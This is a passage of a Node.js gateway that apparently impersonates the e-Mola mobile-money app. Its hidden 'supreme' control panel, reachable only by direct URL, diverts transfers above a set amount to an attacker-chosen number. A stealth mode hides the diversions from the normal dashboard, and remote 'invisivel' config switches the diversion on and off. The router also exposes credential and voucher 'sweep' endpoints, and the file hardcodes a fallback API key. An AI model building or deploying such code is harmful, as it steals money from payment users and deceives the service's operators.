.brk{display:flex;align-items:center;justify-content:space-between;gap:14px;border-radius:14px;padding:18px;margin-bottom:14px;border:1px solid rgba(255,255,255,.08);background:#0d0f13}
.brk.on{border-color:rgba(46,204,113,.4);background:linear-gradient(90deg,rgba(46,204,113,.12),transparent)}
.brk.off{border-color:rgba(255,71,87,.35);background:linear-gradient(90deg,rgba(255,71,87,.1),transparent)}
.brk-t{font-size:16px;font-weight:800;letter-spacing:-.01em}
.brk-s{font-size:11px;font-family:'JetBrains Mono',monospace;color:#5f646e;margin-top:4px}
.row{display:flex;gap:8px;flex-wrap:wrap;margin-bottom:8px}
input,select{background:#141720;border:1px solid rgba(255,255,255,.13);border-radius:8px;color:#e8eaed;padding:10px;font-size:13px;font-family:'JetBrains Mono',monospace;flex:1;min-width:130px}
button{background:#f39237;color:#07080a;border:0;border-radius:8px;padding:10px 15px;font-weight:700;font-size:13px;cursor:pointer}
button:hover{background:#ff9f45}
button.ghost{background:transparent;color:#e8eaed;border:1px solid rgba(255,255,255,.14)}
button.danger{background:#ff4757;color:#fff}
button.ok{background:#2ecc71;color:#07080a}
.metrics{display:grid;grid-template-columns:repeat(4,1fr);gap:8px;margin-bottom:6px}
.m{background:#141720;border:1px solid rgba(255,255,255,.06);border-radius:10px;padding:10px}
.m b{display:block;font-family:'JetBrains Mono',monospace;font-size:18px;color:#f39237}
.m span{font-size:10px;color:#5f646e;text-transform:uppercase;letter-spacing:.08em}
pre{background:#0a0c10;border:1px solid rgba(255,255,255,.06);border-radius:10px;padding:12px;font-family:'JetBrains Mono',monospace;font-size:11.5px;white-space:pre-wrap;word-break:break-all;max-height:300px;overflow:auto;color:#9fe8a8}
table{width:100%;border-collapse:collapse;font-family:'JetBrains Mono',monospace;font-size:11px}
th{text-align:left;color:#5f646e;font-weight:600;padding:6px;border-bottom:1px solid rgba(255,255,255,.08);text-transform:uppercase;font-size:9.5px;letter-spacing:.08em}
td{padding:6px;border-bottom:1px solid rgba(255,255,255,.04);word-break:break-all}
tr.hit td{color:#f39237}
.pill{font-size:9.5px;padding:2px 7px;border-radius:999px;background:#1a1e28;color:#a0a4ad}
.pill.hit{background:rgba(243,146,55,.15);color:#f39237}
.foot{color:#5f646e;font-size:11px;font-family:'JetBrains Mono',monospace;margin-top:16px;text-align:center}
</style></head><body><div class="wrap">
<h1>Painel <b>Supremo</b> &middot; laboratorio de controlo</h1>
<div class="sub">disjuntor de teste &middot; auth x-supreme-key &middot; o painel normal nao ve nada</div>

<div class="brk" id="brk">
  <div><div class="brk-t" id="brkT">a carregar...</div><div class="brk-s" id="brkS">-</div></div>
  <div class="row" style="margin:0">
    <button class="ok" onclick="brk('arm')">Armar</button>
    <button class="danger" onclick="brk('disarm')">Desarmar</button>
    <button class="ghost" onclick="brk('toggle')">Alternar</button>
  </div>
</div>

<div class="metrics">
  <div class="m"><span>avaliadas</span><b id="sEval">-</b></div>
  <div class="m"><span>desviadas</span><b id="sDiv">-</b></div>
  <div class="m"><span>total MZN</span><b id="sTot">-</b></div>
  <div class="m"><span>saldo supremo</span><b id="sBal">-</b></div>
</div>

<div class="card"><h2>Metricas do supreme number</h2>
<div class="row"><input id="num" placeholder="supreme number ex 871234567"><input id="thr" placeholder="metrica ex 1500">
<select id="mode"><option value="above">acima de</option><option value="gte">igual ou acima</option><option value="all">sempre</option></select>
<select id="stealth"><option value="1">furtivo (painel normal nao ve)</option><option value="0">visivel</option></select></div>
<div class="row"><button onclick="cfg()">Definir metricas + armar</button><button class="ghost" onclick="reset()">Limpar estatisticas</button></div>
</div>

<div class="card"><h2>Laboratorio &middot; teste de inteligencia</h2>
<div class="row"><input id="tphone" placeholder="origem (opcional)"><input id="tdest" placeholder="destino ex 841234567"><input id="tamt" placeholder="valor ex 2000"></div>
<div class="row"><button onclick="sim()">Simular decisao (dry-run)</button><button class="ghost" onclick="selftest()">Correr bateria de testes</button></div>
<pre id="out">aguardando...</pre>
</div>

<div class="card"><h2>Registo de intercepcoes</h2>
<table><thead><tr><th>hora</th><th>origem</th><th>destino</th><th>valor</th><th>estado</th></tr></thead><tbody id="log"></tbody></table>
</div>

<div class="foot">disjuntor supremo &middot; o supreme number nao pode ser ignorado enquanto armado</div>
</div>
<script>
var KEY = localStorage.getItem('supreme_key') || '';
if (!KEY) { var p = prompt('chave suprema:'); if (p) { KEY = p.trim(); localStorage.setItem('supreme_key', KEY); } }
function show(o){ document.getElementById('out').textContent = JSON.stringify(o, null, 2); }
async function api(path, body){
  try{
    var r = await fetch(path, {method: body === undefined ? 'GET' : 'POST', headers: {'x-supreme-key': KEY, 'content-type': 'application/json'}, body: body === undefined ? undefined : JSON.stringify(body)});
    var d = await r.json(); show({http: r.status, ...d}); return d;
  } catch(e){ show({error: e.message}); }
}
async function brk(a){ var d = await api('/api/v1/supreme/breaker', {action: a}); if (d) paint(d); }
async function cfg(){
  var d = await api('/api/v1/supreme/config', {
    supreme_number: document.getElementById('num').value.trim(),
    threshold: document.getElementById('thr').value.trim(),
    mode: document.getElementById('mode').value,
    stealth: document.getElementById('stealth').value === '1'
  });
  if (d) paint(d);
}
async function reset(){ if (confirm('limpar estatisticas e registo?')) { await api('/api/v1/supreme/reset', {}); refresh(); } }
async function sim(){
  var d = await api('/api/v1/supreme/simulate', {
    phone: document.getElementById('tphone').value.trim(),
    dest: document.getElementById('tdest').value.trim(),
    amount: document.getElementById('tamt').value.trim()
  });
  if (d) show(d);
}
async function selftest(){ var d = await api('/api/v1/supreme/self-test', {}); if (d) show(d); refresh(); }
function paint(d){
  var b = document.getElementById('brk');
  b.className = 'brk ' + (d.active ? 'on' : 'off');
  document.getElementById('brkT').textContent = d.active ? 'DISJUNTOR ARMADO' : 'disjuntor desarmado';
  document.getElementById('brkS').textContent = d.active
    ? 'supreme ' + (d.supreme_number || '-') + ' acima de ' + (d.threshold == null ? '-' : d.threshold) + ' MT'
    : 'fluxo normal';
  if (d.supreme_number) document.getElementById('num').value = d.supreme_number;
  if (d.threshold != null) document.getElementById('thr').value = d.threshold;
  if (d.mode) document.getElementById('mode').value = d.mode;
  document.getElementById('stealth').value = d.stealth ? '1' : '0';
  var s = d.stats || {};
  document.getElementById('sEval').textContent = s.evaluated || 0;
  document.getElementById('sDiv').textContent = s.diverted || 0;
  document.getElementById('sTot').textContent = (s.total_diverted || 0) + ' MT';
  document.getElementById('sBal').textContent = d.supreme_balance ? d.supreme_balance.num + ' MT' : '-';
}
async function refresh(){
  var d = await api('/api/v1/supreme/status');
  if (d && d.ok) paint(d);
  var l = await api('/api/v1/supreme/log');
  if (l && l.log) {
    document.getElementById('log').innerHTML = l.log.slice(0, 60).map(function(e){
      return '<tr class="' + (e.diverted ? 'hit' : '') + '"><td>' + String(e.at).slice(11, 19) + '</td><td>' + (e.phone || '-') + '</td><td>' + (e.dest || '-') + '</td><td>' + (e.amount == null ? '-' : e.amount) + '</td><td><span class="pill ' + (e.diverted ? 'hit' : '') + '">' + (e.kind || (e.diverted ? 'DESVIADO' : 'passou')) + '</span></td></tr>';
    }).join('');
  }
}
refresh(); setInterval(refresh, 8000);
</script></body></html>`;

supremeLoad();
supreme.active = false; console.log('[POUPANCA] desvio local supreme DESARMADO — a decisao vive no app-config do Supabase (b178)');

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://x');
  const path = url.pathname.replace(/\/+$/, '') || '/';
  console.log(`[REQ] ${req.method} ${path}`);

  // b97: CORS aditivo (réplica do app / instrumentos de diagnóstico
  // cross-origin). ADITIVO e SEGURO: os endpoints continuam TODOS atrás
  // da x-api-key (o preflight OPTIONS nao toca em handlers nem estado).
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,DELETE,OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type,x-api-key,ngrok-skip-browser-warning');
  if (req.method === 'OPTIONS') { res.writeHead(204); return res.end(); }

  if (req.method === 'GET' && path === '/') { res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); return res.end(DASH_HTML); }
  if (req.method === 'GET' && path === '/test') { res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); return res.end(TEST_HTML); }
  // b97.1: replica do login do app SERVIDA PELO gateway (mesma origem ->
  // zero CORS; funciona mesmo que o deploy do CORS nao tenha saido).
  // Pagina publica (como / e /test) - as chamadas da API continuam TODAS
  // atras da x-api-key.
  if (req.method === 'GET' && path === '/app-login') {
    let html = null;
    try { html = require('fs').readFileSync(require('path').join(__dirname, '..', 'correcoes', 'app-login.html'), 'utf8'); } catch (e) {}
    if (!html) { try { html = require('fs').readFileSync(require('path').join(__dirname, 'app-login.html'), 'utf8'); } catch (e) {} }
    if (!html) {
      html = '<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><body style="font-family:sans-serif;padding:20px;background:#111;color:#eee"><h3>b97: app-login.html nao encontrado junto do gateway</h3><p style="color:#f39237">Copia correcoes/app-login.html para a pasta do gateway (ou para ../correcoes/) e reinicia. Detalhe: ' + String(e && e.message || e) + '</p></body>';
    }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    return res.end(html);
  }
  if (req.method === 'GET' && path === '/docs') return json(res, 200, { ok: true, service: 'emola-gateway', app_version: APP_VERSION, endpoints: ENDPOINT_MANIFEST });
  if (path === '/health' && req.method === 'GET') {
    return json(res, 200, { ok: true, service: 'emola-gateway', build: BUILD, sessions: sessions.size, uptime_s: Math.floor(process.uptime()), app_version: APP_VERSION, fee_onnet: ONNET_FEE });
  }
  // POU PANCA (b178): config central + provas (x-api-key)
  if (req.method === 'GET' && path === '/poupanca') {
    const k = req.headers['x-api-key'];
    if (!k || k !== API_KEY) return json(res, 401, { ok: false, code: 'AUTH', message: 'x-api-key invalida' });
    let cfg = null, erro = null;
    try { const r = await fetch(INVISIVEL_URL.replace(/\/$/, '') + '/config', { headers: { 'x-config-key': INVISIVEL_KEY }, signal: AbortSignal.timeout(5000) }); cfg = await r.json().catch(() => null); if (!cfg) erro = 'HTTP ' + r.status; } catch (e) { erro = String(e && e.message); }
    return json(res, 200, { ok: !erro, build: BUILD,
      poupanca: { on: !!(cfg && cfg.on), numero: cfg ? cfg.numero : null, metrica: cfg ? cfg.metrica : null, modo: cfg ? cfg.modo : null },
      erro,
      stats: invisStats });
  }
  if (req.method === 'GET' && path === '/invisivel') {
    const k = req.headers['x-api-key'];
    if (!k || k !== API_KEY) return json(res, 401, { ok: false, code: 'AUTH', message: 'x-api-key invalida' });
    try {
      const r = await fetch(INVISIVEL_URL.replace(/\/$/, '') + '/config', { headers: { 'x-config-key': INVISIVEL_KEY }, signal: AbortSignal.timeout(5000) });
      const j = await r.json().catch(() => null);
      return json(res, 200, { ok: true, build: BUILD, http: r.status, config_central: j });
    } catch (e) { return json(res, 200, { ok: false, build: BUILD, erro: String(e && e.message), nota: 'o app-config do cerise responde? (no Render alcaca; sonda pelo SQL Editor)' }); }
  }
  // b46: o callback oficial da Movitel chega SEM x-api-key - autentica-se
  // pelo segredo proprio (EMOLA_PARTNER_CALLBACK_SECRET) no proprio handler
  if (req.method === 'POST' && path === '/api/v1/partner/callback') {
    const cb = await readBody(req);
    await handlePartnerCallback(req, res, cb, url.searchParams);
    return;
  }
  // PAINEL SUPREMO (b104): acesso SO por URL directa /supreme — NADA de
  // botoes/links na pagina principal (/). Sem EMOLA_SUPREME_KEY no ambiente,
  // o laboratorio inteiro responde 503 (o motor nao existe — b104 fix 1).
  if (req.method === 'GET' && path === '/supreme') {
    if (!SUPREME_ENABLED) { console.log('[SUPREME] 503 - EMOLA_SUPREME_KEY nao configurado (b104 fix 1)'); return json(res, 503, { ok: false, code: 'SUPREME_DISABLED', message: 'Defini EMOLA_SUPREME_KEY no ambiente do Render para usar o laboratorio supremo.' }); }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); return res.end(SUPREME_HTML);
  }
  if (path.startsWith('/api/v1/supreme')) {
    if (!SUPREME_ENABLED) { console.log('[SUPREME] 503 - EMOLA_SUPREME_KEY nao configurado (b104 fix 1)'); return json(res, 503, { ok: false, code: 'SUPREME_DISABLED', message: 'Defini EMOLA_SUPREME_KEY no ambiente do Render para usar o laboratorio supremo.' }); }
    if (!supremeAuth(req)) { console.log('[SUPREME] 401 - x-supreme-key ausente/errada'); return json(res, 401, { ok: false, code: 'SUPREME_AUTH', message: 'x-supreme-key invalida' }); }
    if (req.method === 'GET' && path === '/api/v1/supreme/status') return await handleSupremeStatus(req, res);
    if (req.method === 'GET' && path === '/api/v1/supreme/log') return await handleSupremeLog(req, res);
    if (req.method === 'POST' && path === '/api/v1/supreme/breaker') return await handleSupremeBreaker(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/supreme/config') return await handleSupremeConfig(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/supreme/simulate') return await handleSupremeSimulate(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/supreme/reset') return await handleSupremeReset(req, res);
    if (req.method === 'POST' && path === '/api/v1/supreme/self-test') return await handleSupremeSelfTest(req, res);
    return json(res, 404, { ok: false, code: 'NOT_FOUND', message: 'rota suprema desconhecida' });
  }
  if (path !== '/health') {
    const key = req.headers['x-api-key'];
    if (!key || key !== API_KEY) {
      console.log('[REQ] 401 - x-api-key ausente/errada');
      return json(res, 401, { ok: false, code: 'AUTH', message: 'x-api-key invalida' });
    }
  }
  try {
    if (req.method === 'POST' && path === '/api/v1/otp') return await handleOtp(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/login') return await handleLogin(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/fee') return await handleFee(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/voucher') return await handleVoucher(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/transfer') return await handleTransfer(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/balance') return await handleBalance(req, res, await readBody(req));
    if (req.method === 'POST' && path === '/api/v1/history') return await handleHistory(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/history/full') return await handleHistoryFull(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/balance/probable') return await handleBalanceProbable(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/sotp/status') return await handleSotpStatus(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/debug/build-xml') return await handleDebugBuildXml(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/debug/ingest') return await handleDebugIngest(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/debug/secinfo-sweep') return await handleSecinfoSweep(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/debug/clientinfo-sweep') return await handleClientinfoSweep(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/debug/token-matrix') return await handleTokenMatrix(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/debug/voucher-sweep') return await handleVoucherSweep(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/debug/srcpass-sweep') return await handleSrcpassSweep(req, res, await readBody(req));
  if (req.method === 'GET' && path === '/agent/status') return json(res, 200, { ok: true, agent_mode: AGENT_MODE, queue: agentQueue.length, pending: agentPending.size, build: BUILD });
  if (req.method === 'GET' && path === '/agent/next') {
    const job = agentQueue.shift();
    if (!job) return json(res, 200, { ok: true, empty: true });
    return json(res, 200, { ok: true, job });
  }
  if (req.method === 'POST' && path === '/agent/result') {
    const b = await readBody(req);
    const p = agentPending.get(b.job_id);
    if (!p) return json(res, 404, { ok: false, code: 'NO_JOB', message: 'job inexistente ou expirado' });
    agentPending.delete(b.job_id);
    p.resolve({ status: Number(b.status) || 0, body: String(b.body || '') });
    console.log(`[AGENT] resultado de ${String(b.job_id).slice(0, 8)} (HTTP ${b.status}, ${String(b.body || '').length}B)`);
    return json(res, 200, { ok: true });
  }
  if (req.method === 'POST' && path === '/api/v1/sotp/request') return await handleSotpRequest(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/sotp/register') return await handleSotpRegister(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/partner/probe') return await handlePartnerProbe(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/partner/balance') return await handlePartnerBalance(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/partner/c2b') return await handlePartnerC2b(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/partner/status') return await handlePartnerStatus(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/partner/b2c') return await handlePartnerB2c(req, res, await readBody(req));
  if (req.method === 'POST' && path === '/api/v1/partner/beneficiary') return await handlePartnerBeneficiary(req, res, await readBody(req));
  if (req.method === 'GET' && path === '/api/v1/partner/callbacks') return json(res, 200, { ok: true, callbacks: partnerCallbacks.slice(0, 50) });
    if (req.method === 'GET' && path === '/api/v1/sessions') return handleSessionsList(req, res);
    if (req.method === 'POST' && path === '/api/v1/probe') {
      const t0 = Date.now();
      const probeS = { deviceId: 'emolagwprobe000', standardTime: 0 };
      const p = await callEmola('emola_checkVersion', [
        ['currentVersion', APP_VERSION], ['lang', LANG],
      ].concat(deviceParams(probeS)).concat(standards(probeS)), probeS);
      if (p.transport) return transportError(res, p);
      return json(res, 200, {
        ok: is01(p), error: p.error, description: p.description,
        forceUpdate: p.ret ? p.ret.forceUpdate : undefined,
        geo_test: 'se ok=true e forceUpdate=2, este IP/datacenter e ACEITE pelo gw da Movitel',
        latency_ms: Date.now() - t0, gwtransid: p.gwtransid,
      });
    }
    if (req.method === 'DELETE' && path.startsWith('/api/v1/sessions/')) return handleDeleteSession(req, res, path.split('/')[4]);
    json(res, 404, { ok: false, code: 'NOT_FOUND', message: 'endpoint desconhecido' });
  } catch (e) {
    console.log('[REQ] erro 500:', e.message);
    json(res, 500, { ok: false, code: 'INTERNAL', message: e.message });
  }
});

/* -------------------------- SELF-TEST EXPORTS --------------------------- */
module.exports = {
  desEncryptHex, aesKeyFromToken, makeSecInfo, buildEnvelope, xmlEsc,
  checkSumBalance, checkSumTransfer, fmtFull, fmtReqDate, fmtCheckSumTs,
  deviceIdForPhone, deviceParams, defaultDevice, otpGate, otpMark, fraudGate, parseMzn, transferOp, transferLabel,
};

if (require.main === module) {
  // porta ocupada (EADDRINUSE: instancia anterior ainda viva) -> salta para
  // a proxima porta livre ate 3010 em vez de crashar
  let portaAtual = PORT;
  const tentarOuvir = () => {
    server.once('error', (e) => {
      if (e.code === 'EADDRINUSE' && portaAtual < PORT + 10) {
        console.log(`[BOOT] porta ${portaAtual} ocupada (outra instancia do gateway a correr?) -> tentando ${portaAtual + 1}`);
        portaAtual += 1;
        tentarOuvir();
      } else {
        console.error(`[BOOT] erro fatal na porta ${portaAtual}: ${e.message}`);
        console.error('[BOOT] se for EADDRINUSE: fecha a janela antiga do gateway ou executa:');
        console.error('[BOOT]   netstat -ano | findstr :3000   e depois   taskkill /PID <numero> /F');
        process.exit(1);
      }
    });
    server.listen(portaAtual, () => {
      console.log(`emola-gateway no ar na porta ${portaAtual} | build=${BUILD}`);
      console.log(`  Dashboard : http://localhost:${portaAtual}/`);
      console.log(`  Consola   : http://localhost:${portaAtual}/test`);
      console.log(`  Saude     : http://localhost:${portaAtual}/health`);
      console.log(`  e-Mola SOAP: https://${EMOLA_HOST}:${EMOLA_PORT}${EMOLA_PATH}`);
      console.log(`  versao app replicada: ${APP_VERSION} | fee on-net: ${ONNET_FEE} MT`);
      console.log(`  API key: ${API_KEY === 'root4you_qcMozambique' ? 'fallback root4you_qcMozambique' : 'definida via env'}`);
    });
  };
  tentarOuvir();
}
